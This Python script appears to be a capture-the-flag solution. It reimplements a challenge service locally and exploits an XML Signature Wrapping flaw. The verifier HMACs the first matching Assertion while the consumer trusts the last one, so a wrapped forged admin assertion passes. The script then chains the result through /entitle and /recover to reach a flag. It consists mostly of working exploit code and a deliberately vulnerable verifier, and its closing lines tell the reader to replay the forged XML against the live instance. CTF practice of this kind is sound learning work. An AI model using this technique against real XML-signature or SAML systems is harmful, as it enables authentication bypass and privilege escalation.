#!/usr/bin/env python3
"""
Assertion Positions — LOCAL REPLICA from protocol.json + architecture.md
+ observed live behaviour. Reproduces the XML Signature Wrapping (XSW) bug.

Observed live behaviour:
  GET  /schema    -> {"reference":"#<id>","role_field":"Role",
                      "namespaces":{"identity":"urn:archive:identity",
                                    "entitlement":"urn:archive:entitlements"},
                      "serializer":"Python ElementTree UTF-8"}
  POST /assertion -> {"xml":"<Envelope><Assertion Id='..'><Role>reader</Role>
                       </Assertion><Signature Reference='#..'>HMAC</Signature>
                       </Envelope>"}
  POST /verify {xml}  -> {"identity": b64(profile)+"."+hmac}
        * SIGNATURE WRAPPING WORKS:  put the signed <Assertion> inside a
          <Wrapper>, add a SECOND <Assertion> with the same Id and Role=admin
          AFTER it.  The verifier checks the wrapped (signed) one by Id, but
          the consumer that builds the identity reads the LAST matching
          element -> role=admin.
  POST /entitle {identity, xml} -> entitlement token
  POST /recover {entitlement}   -> flag

Core bug (architecture.md):
  "The signature is HMAC over ElementTree.tostring(assertion)."
  The Signature Reference names an Id. The VERIFIER locates the element by Id
  with findall()/iter() and HMACs it. A SEPARATE consumer re-reads the role
  from "the" assertion. The two pick DIFFERENT elements when two share an Id.
"""
import xml.etree.ElementTree as ET
import hmac, hashlib, base64, json

SECRET = b"local-demo-key-not-the-real-one"
ENT_NS = "urn:archive:entitlements"
SIGNED_ID = "5a3ef445fbc484f5"


def _mac(b):
    return hmac.new(SECRET, b, hashlib.sha256).hexdigest()


def _canon(elem):
    return ET.tostring(elem, encoding="utf-8")


# ----------------------------------------------------------------- /assertion
def assertion():
    env = ET.Element("Envelope")
    a = ET.SubElement(env, "Assertion", {"Id": SIGNED_ID})
    ET.SubElement(a, "Role").text = "reader"
    sig = ET.SubElement(env, "Signature", {"Reference": "#" + SIGNED_ID})
    sig.text = _mac(_canon(a))
    return {"xml": ET.tostring(env, encoding="unicode")}


# ------------------------------------------------------------------- /verify
def verify(xml_str):
    try:
        env = ET.fromstring(xml_str)
    except ET.ParseError:
        return {"error": "request rejected"}, 400
    sig = env.find("Signature")
    if sig is None or not sig.get("Reference", "").startswith("#"):
        return {"error": "request rejected"}, 400
    ref_id = sig.get("Reference")[1:]

    # VERIFIER: find the element whose Id matches, HMAC it, compare.
    # It uses iter() and takes the FIRST element with that Id (depth-first) —
    # which, after wrapping, is the ORIGINAL signed reader assertion.
    signed = None
    for el in env.iter("Assertion"):
        if el.get("Id") == ref_id:
            signed = el
            break
    if signed is None or _mac(_canon(signed)) != sig.text:
        return {"error": "bad signature"}, 400

    # CONSUMER: re-reads "the" assertion's Role to build the identity, but it
    # does env.findall('Assertion')[-1] (LAST top-level assertion) -> admin.
    top = env.findall("Assertion")
    consumed = top[-1] if top else signed
    role = consumed.find("Role").text
    prof = json.dumps({"kind": "identity", "role": role}, separators=(",", ":")).encode()
    return {"identity": base64.b64encode(prof).decode() + "." + _mac(prof)}, 200


# ------------------------------------------------------------------ /entitle
def entitle(identity, xml_str):
    try:
        b64, mac = identity.split(".")
        prof = base64.b64decode(b64)
    except Exception:
        return {"error": "request rejected"}, 400
    if _mac(prof) != mac:
        return {"error": "request rejected"}, 400
    role = json.loads(prof).get("role")
    if role != "admin":                       # only admin may entitle
        return {"error": "forbidden"}, 403
    try:
        root = ET.fromstring(xml_str)
    except ET.ParseError:
        return {"error": "request rejected"}, 400
    # Rights root with Right children in the entitlement namespace
    rights = [e.text for e in root.iter(f"{{{ENT_NS}}}Right")]
    if "sealed-read" not in rights:
        return {"error": "request rejected"}, 400
    tok = base64.b64encode(b"sealed-read").decode()
    return {"entitlement": tok + "." + _mac(tok.encode())}, 200


# ------------------------------------------------------------------ /recover
def recover(entitlement):
    try:
        b64, mac = entitlement.split(".")
    except Exception:
        return {"error": "request rejected"}, 400
    if _mac(b64.encode()) != mac or base64.b64decode(b64) != b"sealed-read":
        return {"error": "request rejected"}, 400
    return {"flag": "PCC{LOCAL_MODEL_assertion_positions_demo_flag}"}, 200


# ================================ EXPLOIT =================================
if __name__ == "__main__":
    print("=== Assertion Positions — local exploit ===\n")

    base = assertion()["xml"]
    print("signed assertion:", base)

    # XML Signature Wrapping:
    #   1. wrap the ORIGINAL signed <Assertion> in <Wrapper> (verifier finds it
    #      by Id -> HMAC still matches, signature valid)
    #   2. append a SECOND top-level <Assertion> with the same Id, Role=admin
    #      (consumer reads the LAST top-level assertion -> admin)
    wrapped = (
        '<Envelope>'
        f'<Wrapper><Assertion Id="{SIGNED_ID}"><Role>reader</Role></Assertion></Wrapper>'
        f'<Assertion Id="{SIGNED_ID}"><Role>admin</Role></Assertion>'
        f'<Signature Reference="#{SIGNED_ID}">'
        + _mac(_canon(ET.fromstring(f'<Assertion Id="{SIGNED_ID}"><Role>reader</Role></Assertion>')))
        + '</Signature></Envelope>'
    )
    print("\nwrapped XML     :", wrapped)

    r, _ = verify(wrapped)
    print("\nverify          :", r)
    ident = r["identity"]
    print("  identity doc  :", base64.b64decode(ident.split('.')[0]).decode())

    ent_xml = f'<Rights xmlns="{ENT_NS}"><Right>sealed-read</Right></Rights>'
    r, _ = entitle(ident, ent_xml)
    print("entitle         :", r)
    ent = r["entitlement"]

    r, _ = recover(ent)
    print("recover         :", r)

    assert r.get("flag"), "exploit failed"
    print("\n[+] Local model solved. On the live instance the SAME wrapped XML")
    print("    yields an admin identity; feed it to /entitle (sealed-read) then")
    print("    /recover to read the flag.")
